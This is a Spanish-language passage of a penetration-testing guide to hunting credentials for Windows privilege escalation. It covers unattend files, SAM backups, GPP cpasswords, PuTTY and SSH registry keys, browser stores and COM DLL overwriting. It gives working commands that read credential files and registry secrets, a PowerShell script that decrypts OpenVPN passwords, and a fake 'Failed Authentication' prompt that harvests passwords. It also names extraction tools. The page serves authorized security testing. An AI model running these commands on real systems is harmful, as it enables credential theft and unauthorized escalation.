### <span class="translation-source-anchor" id="java-server-plugin-archives-and-credential-reuse"></span>Archivos de complementos de servidor Java y reutilización de credenciales

Algunos complementos de servidor Java se distribuyen como archivos JAR en el directorio `plugins` de un servidor. Un complemento personalizado legible puede contener una configuración o bytecode con una credencial de servicio incrustada. Revise el archivo solo si tiene autorización y no incluya los secretos recuperados en la salida de enumeración rutinaria. La ruta de un complemento, por sí sola, no demuestra que exista un secreto, y una contraseña de servicio recuperada solo permite obtener mayores privilegios si también es válida para una cuenta con más privilegios. Compruebe las ACL de los archivos pertinentes y sustituya las credenciales reutilizadas por secretos distintos. Consulta la [guía de instalación de plugins de PaperMC](https://docs.papermc.io/paper/adding-plugins/) para conocer la estructura de directorios y la [documentación de Oracle sobre archivos JAR](https://docs.oracle.com/javase/8/docs/technotes/guides/jar/index.html) para consultar el contenido de los archivos.

### <span class="translation-source-anchor" id="openfire-embedded-database-credentials"></span>Credenciales de la base de datos integrada de Openfire

Una instalación de Openfire que use su base de datos integrada puede guardar `openfire.script` en `Openfire\embedded-db`. Si la cuenta actual tiene permiso para leerlo, revisa conjuntamente los registros `OFUSER` y la propiedad `passwordKey`. La [documentación de Openfire sobre proveedores de usuarios](https://download.igniterealtime.org/openfire/docs/latest/documentation/javadoc/org/jivesoftware/openfire/user/DefaultUserProvider.html) indica que las contraseñas pueden almacenarse en texto sin formato o cifrarse con una clave contenida en esa propiedad. Una contraseña recuperada solo es relevante para la escalada si sigue siendo válida para una identidad con más privilegios; el nombre del archivo por sí solo no demuestra ni que se pueda leer ni que se reutilicen las credenciales. La ruta sirve como indicio para el inventario; evita incluir el contenido de la base de datos y las credenciales en los resultados de la enumeración rutinaria.

El archivo independiente `Openfire\conf\openfire.xml` puede revelar los puertos configurados de la consola de administración y la interfaz de enlace, incluso cuando se usa una base de datos externa. Openfire suele enlazar su consola de administración a la interfaz de loopback; aun así, una cuenta local puede acceder a esa dirección si el servicio de escucha está activo. Comprueba conjuntamente el servicio de escucha real, el rol de administración autorizado, la política de carga de plugins y la identidad del servicio de Openfire. Un administrador que pueda instalar un plugin puede hacer que se ejecute código del plugin en el contexto del servicio; esto puede otorgar muchos privilegios si el servicio se ejecuta como LocalSystem. Que coincida la contraseña de una cuenta o que una ruta de configuración sea legible no demuestra por sí solo el acceso a la consola de administración ni la ejecución de código. Consulta la [guía de instalación y administración de plugins](https://download.igniterealtime.org/openfire/docs/latest/documentation/install-guide.html) del proveedor y la [propiedad de la API para cargar plugins](https://download.igniterealtime.org/openfire/docs/latest/documentation/javadoc/org/jivesoftware/admin/servlet/PluginServlet.html).

### <span class="translation-source-anchor" id="forensic-management-server-configuration"></span>Configuración del servidor de administración forense

Las configuraciones del servidor de Velociraptor, cuyo nombre habitual es `server.config.yaml`, pueden contener `CA.private_key` de la CA interna. Si un usuario con menos privilegios puede leer esa clave, podría generar un certificado de cliente para la API. Que esto permita obtener más privilegios depende de los roles de usuario del servidor, la accesibilidad de la API y la identidad con la que se ejecuta el servidor o el agente de destino. La configuración de un cliente contiene material distinto; encontrarla no demuestra que se tenga acceso a la CA del servidor. Algunas implementaciones mantienen la clave privada de la CA sin conexión, por lo que una configuración del servidor legible también podría no incluir la clave de firma.

En un servidor Windows, inspecciona la ACL de la configuración del **servidor** en su directorio de instalación y de cualquier copia de seguridad protegida. Una ubicación posible es `%ProgramFiles%\VelociraptorServer\server.config.yaml`; si la ruta configurada para el servicio es distinta, utiliza esa. Confirma que la identidad actual puede leer el archivo y que `CA.private_key` está realmente presente. Evita imprimir la clave privada en los registros o en los resultados de la enumeración. El flujo de trabajo `config api_client` del proveedor utiliza la clave de CA para emitir un certificado de cliente, pero también se necesita un rol efectivo en el servidor; crear o cambiar uno puede requerir acceso de escritura al almacén de datos o un reinicio. Una identidad privilegiada existente en el servidor puede ofrecer una vía incluso cuando no se dispone de esos permisos de escritura. Las consultas a la API con permisos de ejecución se ejecutan en el contexto del servidor o agente pertinente, que puede tener privilegios elevados.

Proteja la configuración del servidor y las copias de seguridad con ACL restrictivas, mantenga sin conexión la clave de firma de la CA siempre que sea posible y limite los roles de la API y el acceso al servicio de escucha. Consulte la [documentación de la API de Velociraptor](https://docs.velociraptor.app/docs/server_automation/server_api/) y las [directrices de configuración de seguridad](https://docs.velociraptor.app/docs/deployment/security/).

### <span class="translation-source-anchor" id="putty-creds"></span>Credenciales de PuTTY

```bash
reg query "HKCU\Software\SimonTatham\PuTTY\Sessions" /s | findstr "HKEY_CURRENT_USER HostName PortNumber UserName PublicKeyFile PortForwardings ConnectionSharing ProxyPassword ProxyUsername" #Check the values saved in each session, user/password could be there
```

Solar-PuTTY es un administrador de sesiones independiente. Su almacén cifrado nativo puede encontrarse en `%APPDATA%\SolarWinds\FreeTools\Solar-PuTTY\data.dat`, mientras que una copia de seguridad exportada de las sesiones puede llamarse `sessions-backup.dat` y almacenarse en otro lugar. La [guía de exportación de SolarWinds](https://thwack.solarwinds.com/discussion/comment/115591) indica que las exportaciones están cifradas con contraseña y pueden contener sesiones, claves, scripts, etiquetas y relaciones; su [foro de soporte](https://thwack.solarwinds.com/discussion/4520/saved-session-lost) identifica el almacén nativo. Compruebe primero los permisos y las rutas de los archivos. Encontrar cualquiera de estos archivos no revela su contraseña ni demuestra que alguna credencial guardada siga siendo válida o tenga privilegios superiores.

### <span class="translation-source-anchor" id="putty-ssh-host-keys"></span>Claves de host SSH de PuTTY

```
reg query HKCU\Software\SimonTatham\PuTTY\SshHostKeys\
```

### <span class="translation-source-anchor" id="ssh-keys-in-registry"></span>Claves SSH en el registro

Las claves privadas SSH pueden almacenarse dentro de la clave del registro `HKCU\Software\OpenSSH\Agent\Keys`, así que compruebe si hay algo interesante allí:

```bash
reg query 'HKEY_CURRENT_USER\Software\OpenSSH\Agent\Keys'
```

Si encuentra alguna entrada en esa ruta, probablemente será una clave SSH guardada. Se almacena cifrada, pero se puede descifrar fácilmente usando [https://github.com/ropnop/windows_sshagent_extract](https://github.com/ropnop/windows_sshagent_extract).\
Aquí encontrará más información sobre esta técnica: [https://blog.ropnop.com/extracting-ssh-private-keys-from-windows-10-ssh-agent/](https://blog.ropnop.com/extracting-ssh-private-keys-from-windows-10-ssh-agent/)<sup>[[37]](#references)</sup>

Si el servicio `ssh-agent` no está en ejecución y quiere que se inicie automáticamente al arrancar, ejecute:

```bash
Get-Service ssh-agent | Set-Service -StartupType Automatic -PassThru | Start-Service
```

> [!TIP]
> Parece que esta técnica ya no es válida. Intenté crear algunas claves SSH, añadirlas con `ssh-add` e iniciar sesión en una máquina mediante SSH. El registro HKCU\Software\OpenSSH\Agent\Keys no existe y Procmon no detectó el uso de `dpapi.dll` durante la autenticación con clave asimétrica.

### <span class="translation-source-anchor" id="unattended-files"></span>Archivos de instalación desatendida

```
C:\Windows\sysprep\sysprep.xml
C:\Windows\sysprep\sysprep.inf
C:\Windows\sysprep.inf
C:\Windows\Panther\Unattended.xml
C:\Windows\Panther\Unattend.xml
C:\Windows\Panther\Unattend\Unattend.xml
C:\Windows\Panther\Unattend\Unattended.xml
C:\Windows\System32\Sysprep\unattend.xml
C:\Windows\System32\Sysprep\unattended.xml
C:\unattend.txt
C:\unattend.inf
dir /s *sysprep.inf *sysprep.xml *unattended.xml *unattend.xml *unattend.txt 2>nul
```

También puede buscar estos archivos con **metasploit**: _post/windows/gather/enum_unattend_

Contenido de ejemplo:

```xml
<component name="Microsoft-Windows-Shell-Setup" publicKeyToken="31bf3856ad364e35" language="neutral" versionScope="nonSxS" processorArchitecture="amd64">
    <AutoLogon>
     <Password>U2VjcmV0U2VjdXJlUGFzc3dvcmQxMjM0Kgo==</Password>
     <Enabled>true</Enabled>
     <Username>Administrateur</Username>
    </AutoLogon>

    <UserAccounts>
     <LocalAccounts>
      <LocalAccount wcm:action="add">
       <Password>*SENSITIVE*DATA*DELETED*</Password>
       <Group>administrators;users</Group>
       <Name>Administrateur</Name>
      </LocalAccount>
     </LocalAccounts>
    </UserAccounts>
```

### <span class="translation-source-anchor" id="sam--system-backups"></span>Copias de seguridad de SAM y SYSTEM

```bash
# Usually %SYSTEMROOT% = C:\Windows
%SYSTEMROOT%\repair\SAM
%SYSTEMROOT%\System32\config\RegBack\SAM
%SYSTEMROOT%\System32\config\SAM
%SYSTEMROOT%\repair\system
%SYSTEMROOT%\System32\config\SYSTEM
%SYSTEMROOT%\System32\config\RegBack\system
```

Los archivos de copia de seguridad legibles de Windows Imaging (`.wim`) también pueden contener los archivos de registro sin conexión `SAM`, `SECURITY` y `SYSTEM`. Dé prioridad a los directorios de copias de seguridad o imágenes accesibles localmente y examine los **nombres de los elementos** de una imagen antes de extraer nada; el nombre de archivo `.wim` por sí solo no demuestra que los archivos de registro estén expuestos, y las imágenes habituales `install.wim`, `boot.wim` y de recuperación suelen ser pistas falsas. Un recurso compartido SMB es una vía de acceso independiente y solo debe comprobarse si está dentro del alcance. Consulta la [guía de imágenes de Windows](https://learn.microsoft.com/en-us/windows-hardware/manufacture/desktop/work-with-windows-images) de Microsoft y la [referencia de archivos de hive del Registro](https://learn.microsoft.com/en-us/windows/win32/sysinfo/registry-hives).

### <span class="translation-source-anchor" id="cloud-credentials"></span>Credenciales en la nube

```bash
#From user home
.aws\credentials
AppData\Roaming\gcloud\credentials.db
AppData\Roaming\gcloud\legacy_credentials
AppData\Roaming\gcloud\access_tokens.db
.azure\accessTokens.json
.azure\azureProfile.json
```

### <span class="translation-source-anchor" id="mcafee-sitelistxml"></span>Lista de sitios de McAfee.xml

Busca un archivo llamado **SiteList.xml**

### <span class="translation-source-anchor" id="cached-gpp-password"></span>Contraseña de GPP almacenada en caché

Anteriormente, había una función que permitía implementar cuentas de administrador local personalizadas en un grupo de máquinas mediante las Preferencias de directiva de grupo (GPP). Sin embargo, este método presentaba importantes fallos de seguridad. En primer lugar, cualquier usuario del dominio podía acceder a los objetos de directiva de grupo (GPO), almacenados como archivos XML en SYSVOL. En segundo lugar, cualquier usuario autenticado podía descifrar las contraseñas de estas GPP, cifradas con AES256 mediante una clave predeterminada documentada públicamente. Esto suponía un riesgo grave, ya que podía permitir que los usuarios obtuvieran privilegios elevados.

Para mitigar este riesgo, se desarrolló una función que busca archivos GPP almacenados localmente en caché que contengan un campo "cpassword" no vacío. Al encontrar uno de estos archivos, la función descifra la contraseña y devuelve un objeto personalizado de PowerShell. Este objeto incluye detalles sobre la GPP y la ubicación del archivo, lo que facilita la identificación y corrección de esta vulnerabilidad de seguridad.

Busca estos archivos en `C:\ProgramData\Microsoft\Group Policy\history` o en _**C:\Documents y Settings\All Users\Application Data\Microsoft\Group Policy\history** (anteriores a Windows Vista)_ :

- Groups.xml
- Services.xml
- Scheduledtasks.xml
- DataSources.xml
- Printers.xml
- Drives.xml

**Para descifrar la cPassword:**

```bash
#To decrypt these passwords you can decrypt it using
gpp-decrypt j1Uyj3Vx8TY9LtLZil2uAuZkFQA/4latT76ZwgdHdhw
```

Usa crackmapexec para obtener las contraseñas:

```bash
crackmapexec smb 10.10.10.10 -u username -p pwd -M gpp_autologin
```

### <span class="translation-source-anchor" id="iis-web-config"></span>Configuración web de IIS

```bash
Get-Childitem –Path C:\inetpub\ -Include web.config -File -Recurse -ErrorAction SilentlyContinue
```

```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\Config\web.config
type C:\Windows\Microsoft.NET\Framework644.0.30319\Config\web.config | findstr connectionString
C:\inetpub\wwwroot\web.config
```

```bash
Get-Childitem –Path C:\inetpub\ -Include web.config -File -Recurse -ErrorAction SilentlyContinue
Get-Childitem –Path C:\xampp\ -Include web.config -File -Recurse -ErrorAction SilentlyContinue
```

Ejemplo de web.config con credenciales:

```xml
<authentication mode="Forms">
    <forms name="login" loginUrl="/admin">
        <credentials passwordFormat = "Clear">
            <user name="Administrator" password="SuperAdminPassword" />
        </credentials>
    </forms>
</authentication>
```

### <span class="translation-source-anchor" id="backup-archives-in-an-iis-webroot"></span>Archivos de copia de seguridad en la raíz web de IIS

Una copia de seguridad ZIP antigua ubicada directamente en una raíz web servida puede exponer archivos de configuración anteriores y credenciales reutilizables. Comprueba la ruta física configurada del sitio y si realmente se puede acceder al archivo a través de HTTP antes de considerarlo una exposición. La ruta predeterminada `C:\inetpub\wwwroot` es solo una posibilidad. Un inventario local rápido puede enumerar nombres y tamaños sin abrir los archivos:

```powershell
Get-ChildItem -LiteralPath 'C:\inetpub\wwwroot' -File -Filter '*.zip' -ErrorAction SilentlyContinue |
  Where-Object Name -Match 'backup' | Select-Object Name, Length
```

El nombre de un archivo comprimido no demuestra que contenga un secreto ni que una credencial recuperada otorgue privilegios superiores.

### <span class="translation-source-anchor" id="openvpn-credentials"></span>Credenciales de OpenVPN

```csharp
Add-Type -AssemblyName System.Security
$keys = Get-ChildItem "HKCU:\Software\OpenVPN-GUI\configs"
$items = $keys | ForEach-Object {Get-ItemProperty $_.PsPath}

foreach ($item in $items)
{
  $encryptedbytes=$item.'auth-data'
  $entropy=$item.'entropy'
  $entropy=$entropy[0..(($entropy.Length)-2)]

  $decryptedbytes = [System.Security.Cryptography.ProtectedData]::Unprotect(
    $encryptedBytes,
    $entropy,
    [System.Security.Cryptography.DataProtectionScope]::CurrentUser)

  Write-Host ([System.Text.Encoding]::Unicode.GetString($decryptedbytes))
}
```

### <span class="translation-source-anchor" id="logs"></span>Registros

```bash
# IIS
C:\inetpub\logs\LogFiles\*

#Apache
Get-Childitem –Path C:\ -Include access.log,error.log -File -Recurse -ErrorAction SilentlyContinue
```

### <span class="translation-source-anchor" id="ask-for-credentials"></span>Solicitar credenciales

Siempre puedes **pedirle al usuario que introduzca sus credenciales o incluso las de otro usuario** si crees que las conoce (ten en cuenta que **pedir** directamente al cliente las **credenciales** es realmente **arriesgado**):

```bash
$cred = $host.ui.promptforcredential('Failed Authentication','',[Environment]::UserDomainName+'\'+[Environment]::UserName,[Environment]::UserDomainName); $cred.getnetworkcredential().password
$cred = $host.ui.promptforcredential('Failed Authentication','',[Environment]::UserDomainName+'\\'+'anotherusername',[Environment]::UserDomainName); $cred.getnetworkcredential().password

#Get plaintext
$cred.GetNetworkCredential() | fl
```

### <span class="translation-source-anchor" id="possible-filenames-containing-credentials"></span>**Posibles nombres de archivo que contienen credenciales**

Archivos conocidos que hace algún tiempo contenían **contraseñas** en **texto sin cifrar** o **Base64**

```bash
$env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history
vnc.ini, ultravnc.ini, *vnc*
web.config
php.ini httpd.conf httpd-xampp.conf my.ini my.cnf (XAMPP, Apache, PHP)
SiteList.xml #McAfee
ConsoleHost_history.txt #PS-History
*.gpg
*.pgp
*config*.php
elasticsearch.y*ml
kibana.y*ml
*.p12
*.der
*.csr
*.cer
known_hosts
id_rsa
id_dsa
*.ovpn
anaconda-ks.cfg
hostapd.conf
rsyncd.conf
cesi.conf
supervisord.conf
tomcat-users.xml
*.kdbx
*.psafe3
KeePass.config
Ntds.dit
SAM
SYSTEM
FreeSSHDservice.ini
access.log
error.log
server.xml
ConsoleHost_history.txt
setupinfo
setupinfo.bak
key3.db         #Firefox
key4.db         #Firefox
places.sqlite   #Firefox
"Login Data"    #Chrome
Cookies         #Chrome
Bookmarks       #Chrome
History         #Chrome
TypedURLsTime   #IE
TypedURLs       #IE
%SYSTEMDRIVE%\pagefile.sys
%WINDIR%\debug\NetSetup.log
%WINDIR%\repair\sam
%WINDIR%\repair\system
%WINDIR%\repair\software, %WINDIR%\repair\security
%WINDIR%\iis6.log
%WINDIR%\system32\config\AppEvent.Evt
%WINDIR%\system32\config\SecEvent.Evt
%WINDIR%\system32\config\default.sav
%WINDIR%\system32\config\security.sav
%WINDIR%\system32\config\software.sav
%WINDIR%\system32\config\system.sav
%WINDIR%\system32\CCM\logs\*.log
%USERPROFILE%\ntuser.dat
%USERPROFILE%\LocalS~1\Tempor~1\Content.IE5\index.dat
```

#### <span class="translation-source-anchor" id="filename-list-variant-without-the-password-safe-extension"></span>Variante de la lista de nombres de archivo sin la extensión de Password Safe

```bash
$env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history
vnc.ini, ultravnc.ini, *vnc*
web.config
php.ini httpd.conf httpd-xampp.conf my.ini my.cnf (XAMPP, Apache, PHP)
SiteList.xml #McAfee
ConsoleHost_history.txt #PS-History
*.gpg
*.pgp
*config*.php
elasticsearch.y*ml
kibana.y*ml
*.p12
*.der
*.csr
*.cer
known_hosts
id_rsa
id_dsa
*.ovpn
anaconda-ks.cfg
hostapd.conf
rsyncd.conf
cesi.conf
supervisord.conf
tomcat-users.xml
*.kdbx
KeePass.config
Ntds.dit
SAM
SYSTEM
FreeSSHDservice.ini
access.log
error.log
server.xml
ConsoleHost_history.txt
setupinfo
setupinfo.bak
key3.db         #Firefox
key4.db         #Firefox
places.sqlite   #Firefox
"Login Data"    #Chrome
Cookies         #Chrome
Bookmarks       #Chrome
History         #Chrome
TypedURLsTime   #IE
TypedURLs       #IE
%SYSTEMDRIVE%\pagefile.sys
%WINDIR%\debug\NetSetup.log
%WINDIR%\repair\sam
%WINDIR%\repair\system
%WINDIR%\repair\software, %WINDIR%\repair\security
%WINDIR%\iis6.log
%WINDIR%\system32\config\AppEvent.Evt
%WINDIR%\system32\config\SecEvent.Evt
%WINDIR%\system32\config\default.sav
%WINDIR%\system32\config\security.sav
%WINDIR%\system32\config\software.sav
%WINDIR%\system32\config\system.sav
%WINDIR%\system32\CCM\logs\*.log
%USERPROFILE%\ntuser.dat
%USERPROFILE%\LocalS~1\Tempor~1\Content.IE5\index.dat
```

Las bases de datos de Password Safe v3 suelen usar la extensión `.psafe3`. Considera un nombre de archivo coincidente como un posible almacén cifrado; su presencia no demuestra que puedas leerlo, desbloquearlo ni usar las credenciales guardadas. Al revisar dónde se almacenan estos archivos, comprueba los perfiles de usuario accesibles y las ubicaciones raíz configuradas para compartir archivos.

Del mismo modo, un archivo KeePass `.kdbx` legible es solo un indicio de un almacén cifrado. Para desbloquearlo se necesita la contraseña maestra real y cualquier archivo de clave o factor de cuenta configurado. Si una revisión autorizada encuentra en una entrada un par de hashes LM:NT, verifica la cuenta indicada y si el hash NT está vigente y el servicio NTLM del objetivo lo acepta antes de considerar [pass-the-hash](../ntlm/README.md#pass-the-hash). Una entrada del almacén no concede por sí sola derechos de Administrador o SYSTEM; también deben cumplirse los requisitos de acceso a servicios remotos, los permisos de la cuenta y cualquier paso independiente de ejecución de servicios. El inventario debe indicar la ruta del almacén y si es legible, no mostrar la base de datos ni las credenciales guardadas.

Busca en todos los archivos propuestos:

```
cd C:\
dir /s/b /A:-D RDCMan.settings == *.rdg == *_history* == httpd.conf == .htpasswd == .gitconfig == .git-credentials == Dockerfile == docker-compose.yml == access_tokens.db == accessTokens.json == azureProfile.json == appcmd.exe == scclient.exe == *.gpg$ == *.pgp$ == *config*.php == elasticsearch.y*ml == kibana.y*ml == *.p12$ == *.cer$ == known_hosts == *id_rsa* == *id_dsa* == *.ovpn == tomcat-users.xml == web.config == *.kdbx == *.psafe3 == KeePass.config == Ntds.dit == SAM == SYSTEM == security == software == FreeSSHDservice.ini == sysprep.inf == sysprep.xml == *vnc*.ini == *vnc*.c*nf* == *vnc*.txt == *vnc*.xml == php.ini == https.conf == https-xampp.conf == my.ini == my.cnf == access.log == error.log == server.xml == ConsoleHost_history.txt == pagefile.sys == NetSetup.log == iis6.log == AppEvent.Evt == SecEvent.Evt == default.sav == security.sav == software.sav == system.sav == ntuser.dat == index.dat == bash.exe == wsl.exe 2>nul | findstr /v ".dll"
```

#### <span class="translation-source-anchor" id="search-command-variant-without-the-password-safe-extension"></span>Variante del comando de búsqueda sin la extensión de Password Safe

```
cd C:\
dir /s/b /A:-D RDCMan.settings == *.rdg == *_history* == httpd.conf == .htpasswd == .gitconfig == .git-credentials == Dockerfile == docker-compose.yml == access_tokens.db == accessTokens.json == azureProfile.json == appcmd.exe == scclient.exe == *.gpg$ == *.pgp$ == *config*.php == elasticsearch.y*ml == kibana.y*ml == *.p12$ == *.cer$ == known_hosts == *id_rsa* == *id_dsa* == *.ovpn == tomcat-users.xml == web.config == *.kdbx == KeePass.config == Ntds.dit == SAM == SYSTEM == security == software == FreeSSHDservice.ini == sysprep.inf == sysprep.xml == *vnc*.ini == *vnc*.c*nf* == *vnc*.txt == *vnc*.xml == php.ini == https.conf == https-xampp.conf == my.ini == my.cnf == access.log == error.log == server.xml == ConsoleHost_history.txt == pagefile.sys == NetSetup.log == iis6.log == AppEvent.Evt == SecEvent.Evt == default.sav == security.sav == software.sav == system.sav == ntuser.dat == index.dat == bash.exe == wsl.exe 2>nul | findstr /v ".dll"
```

```
Get-Childitem –Path C:\ -Include *unattend*,*sysprep* -File -Recurse -ErrorAction SilentlyContinue | where {($_.Name -like "*.xml" -or $_.Name -like "*.txt" -or $_.Name -like "*.ini")}
```

### <span class="translation-source-anchor" id="credentials-in-the-recyclebin"></span>Credenciales en la Papelera de reciclaje

También deberías revisar la Papelera para buscar credenciales en su interior

Comprueba las entradas accesibles de la Papelera de reciclaje en busca de copias de seguridad y archivos de configuración eliminados, además de archivos cuyos nombres mencionen explícitamente credenciales. Una copia de seguridad útil `.7z`, `.zip` o `.rar` puede tener meses de antigüedad y un nombre de archivo corriente. Windows almacena la ruta original y la hora de eliminación en un registro `$I` y el archivo eliminado como su entrada emparejada `$R`; inspecciona los metadatos y el acceso de lectura de la identidad actual antes de abrir un archivo comprimido. La visibilidad depende del volumen, el SID de usuario y los permisos de archivo, por lo que una lista vacía no demuestra que no exista ninguna copia de seguridad recuperable. Considera el nombre de un archivo comprimido como candidato para revisión, no como prueba de que contenga un secreto válido.

Un archivo `.pfx` eliminado y accesible también puede ser un indicio de **firma de código** . Si contiene una clave privada accesible, esta puede firmar un script de PowerShell modificado; [PowerShell requiere un certificado de firma de código con una clave privada](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.security/set-authenticodesignature), y [las reglas de publicador de AppLocker evalúan la identidad del firmante y el ámbito de la regla](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/applocker/understanding-the-publisher-rule-condition-in-applocker). La ejecución entre cuentas requiere que la identidad actual pueda modificar el script concreto, que haya una regla efectiva que acepte la firma resultante para el script y la cuenta de destino, y que una tarea programada u otro proceso con privilegios superiores lo ejecute realmente. Un nombre de archivo `.pfx`, el sujeto de un certificado o un script con permisos de escritura, por sí solos, no demuestran que exista esta cadena. Revise los metadatos, las ACL, la directiva y el comando programado antes de abrir material de claves privadas o activar la tarea.

Revise también las bases de datos accesibles de los perfiles de clientes de mensajería, las notas y los archivos recibidos en busca de indicios de credenciales. Una exportación de recuperación de BitLocker puede almacenarse como HTML o TXT, a veces dentro de un archivo de copia de seguridad con nombre. Ese material puede dar acceso a un volumen de datos cifrado independiente que contiene copias de seguridad antiguas; inspeccione el volumen y el archivo únicamente si cuenta con autorización. Si una copia de seguridad incluye `NTDS.dit`, la recuperación sin conexión de credenciales de dominio también requiere el subárbol `SYSTEM` correspondiente, como se describe en el [flujo de trabajo de copias de seguridad y grupos privilegiados](../active-directory-methodology/privileged-groups-and-token-privileges.md). Los nombres de archivo y un volumen bloqueado, por sí solos, no demuestran que exista una clave de recuperación utilizable o una copia de seguridad del dominio.

Para **recuperar contraseñas** guardadas por varios programas, puede usar: [http://www.nirsoft.net/password_recovery_tools.html](http://www.nirsoft.net/password_recovery_tools.html)

### <span class="translation-source-anchor" id="inside-the-registry"></span>Dentro del registro

**Otras posibles claves del registro que contienen credenciales**

```bash
reg query "HKCU\Software\ORL\WinVNC3\Password"
reg query "HKLM\SYSTEM\CurrentControlSet\Services\SNMP" /s
reg query "HKCU\Software\TightVNC\Server"
reg query "HKCU\Software\OpenSSH\Agent\Key"
```

[**Extraer claves OpenSSH del registro.**](https://blog.ropnop.com/extracting-ssh-private-keys-from-windows-10-ssh-agent/)

### <span class="translation-source-anchor" id="browsers-history"></span>Historial de los navegadores

Debe comprobar si hay bases de datos donde se almacenan las contraseñas de **Chrome o Firefox** .\
Debe comprobar si hay bases de datos donde se almacenan las contraseñas de **Chrome, Edge o Firefox** .\
Compruebe también el historial, los marcadores y los favoritos de los navegadores: puede que allí se hayan guardado algunas **contraseñas** .

En el perfil convencional **Default** de Edge del usuario actual, `Login Data` se encuentra en `%LOCALAPPDATA%\Microsoft\Edge\User Data\Default`, mientras que `Local State` está en el directorio superior `User Data`. [Microsoft documenta la ubicación predeterminada del perfil](https://learn.microsoft.com/en-us/deployedge/edge-learnmore-create-user-directory-vars); otro perfil o una directiva `UserDataDir` pueden cambiarla. La presencia de archivos solo es un indicio de almacenamiento de credenciales: confirme que los archivos se pueden leer, que dispone del contexto DPAPI del usuario correspondiente u otro material de claves autorizado, y si un inicio de sesión guardado pertenece a una cuenta con más privilegios. La enumeración de rutas únicamente no requiere abrir la base de datos ni mostrar contraseñas descifradas.

En el caso de Firefox, [Mozilla documenta](https://support.mozilla.org/en-US/kb/recovering-important-data-from-an-old-profile) que `key4.db` y `logins.json` de un perfil son los archivos correspondientes de claves e inicios de sesión cifrados. Su presencia es solo un indicio: compruebe si se pueden leer ambos archivos, si hay entradas guardadas y si una contraseña principal protege la clave antes de concluir que las credenciales se pueden usar. Si una credencial recuperada pertenece a una cuenta de dominio, revise por separado los permisos efectivos de control de grupos de esa cuenta y los [permisos del grupo para leer o descifrar contraseñas de LAPS](../active-directory-methodology/laps.md); los rastros del navegador por sí solos no demuestran una vía de acceso de administrador.

Herramientas para extraer contraseñas de los navegadores:

- Mimikatz: `dpapi::chrome`
- [**SharpWeb**](https://github.com/djhohnstein/SharpWeb)
- [**SharpChromium**](https://github.com/djhohnstein/SharpChromium)
- [**SharpDPAPI**](https://github.com/GhostPack/SharpDPAPI)

### <span class="translation-source-anchor" id="com-dll-overwriting"></span>**Sobrescritura de DLL COM**

**El Modelo de objetos componentes (COM)** es una tecnología integrada en el sistema operativo Windows que permite la **intercomunicación** entre componentes de software escritos en distintos lenguajes. Cada componente COM se **identifica mediante un identificador de clase (CLSID)** y expone su funcionalidad a través de una o varias interfaces, identificadas mediante identificadores de interfaz (IID).

Las clases e interfaces COM se definen en el registro, respectivamente, en **HKEY\CLASSES\ROOT\CLSID** y **HKEY\CLASSES\ROOT\Interface** . Este registro se crea combinando **HKEY\LOCAL\MACHINE\Software\Classes** + **HKEY\CURRENT\USER\Software\Classes** = **HKEY\CLASSES\ROOT.**

Dentro de los CLSID de este registro, puedes encontrar la subclave **InProcServer32** , que contiene un **valor predeterminado** que apunta a una **DLL** y un valor llamado **ThreadingModel** , que puede ser **Apartment** (un solo subproceso), **Free** (multiproceso), **Both** (uno o varios subprocesos) o **Neutral** (independiente del subproceso).

![Historial de navegadores - Sobrescritura de DLL COM: Dentro de los CLSID de este registro, puedes encontrar la subclave InProcServer32, que contiene un valor predeterminado que apunta a una DLL y un valor...](<../../images/image (729).png>)

Básicamente, si puedes **sobrescribir cualquiera de las DLL** que se van a ejecutar, podrías **escalar privilegios** si esa DLL la ejecuta otro usuario.

Para aprender cómo los atacantes utilizan el secuestro de COM como mecanismo de persistencia, consulta:


{{#ref}}
com-hijacking.md
{{#endref}}

### <span class="translation-source-anchor" id="generic-password-search-in-files-and-registry"></span>**Búsqueda genérica de contraseñas en archivos y el registro**

**Buscar contenido en archivos**

```bash
cd C:\ & findstr /SI /M "password" *.xml *.ini *.txt
findstr /si password *.xml *.ini *.txt *.config
findstr /spin "password" *.*
```

**Buscar archivos con un nombre determinado**

```bash
dir /S /B *pass*.txt == *pass*.xml == *pass*.ini == *cred* == *vnc* == *.config*
where /R C:\ user.txt
where /R C:\ *.ini
```

**Buscar nombres de claves y contraseñas en el registro**

```bash
REG QUERY HKLM /F "password" /t REG_SZ /S /K
REG QUERY HKCU /F "password" /t REG_SZ /S /K
REG QUERY HKLM /F "password" /t REG_SZ /S /d
REG QUERY HKCU /F "password" /t REG_SZ /S /d
```

### <span class="translation-source-anchor" id="tools-that-search-for-passwords"></span>Herramientas para buscar contraseñas

[**MSF-Credentials Plugin**](https://github.com/carlospolop/MSF-Credentials) **es un complemento de msf** que he creado para **ejecutar automáticamente todos los módulos POST de Metasploit que buscan credenciales** en la víctima.\
[**Winpeas**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite) busca automáticamente todos los archivos que contienen las contraseñas mencionadas en esta página.\
[**Lazagne**](https://github.com/AlessandroZ/LaZagne) es otra excelente herramienta para extraer contraseñas de un sistema.

La herramienta [**SessionGopher**](https://github.com/Arvanaghi/SessionGopher) busca **sesiones**, **nombres de usuario** y **contraseñas** de varias herramientas que guardan estos datos en texto sin cifrar (PuTTY, WinSCP, FileZilla, SuperPuTTY y RDP).

```bash
Import-Module path\to\SessionGopher.ps1;
Invoke-SessionGopher -Thorough
Invoke-SessionGopher -AllDomain -o
Invoke-SessionGopher -AllDomain -u domain.com\adm-arvanaghi -p s3cr3tP@ss
```

## <span class="translation-source-anchor" id="leaked-handlers"></span>Controladores filtrados

Imagina que **un proceso que se ejecuta como SYSTEM abre un proceso nuevo** (`OpenProcess()`) con **acceso total**. El mismo proceso **también crea un proceso nuevo** (`CreateProcess()`) **con pocos privilegios, pero heredando todos los identificadores abiertos del proceso principal**.\
Luego, si tienes **acceso total al proceso con pocos privilegios**, puedes obtener el **identificador abierto al proceso privilegiado creado** con `OpenProcess()` e **inyectar código shell**.\
[Lee este ejemplo para obtener más información sobre **cómo detectar y explotar esta vulnerabilidad**.](leaked-handle-exploitation.md)\
[Lee esta **otra publicación para obtener una explicación más completa sobre cómo probar y abusar de otros identificadores abiertos de procesos e hilos heredados con distintos niveles de permisos (no solo acceso total)**](http://dronesec.pw/blog/2019/08/22/exploiting-leaked-process-and-thread-handles/).

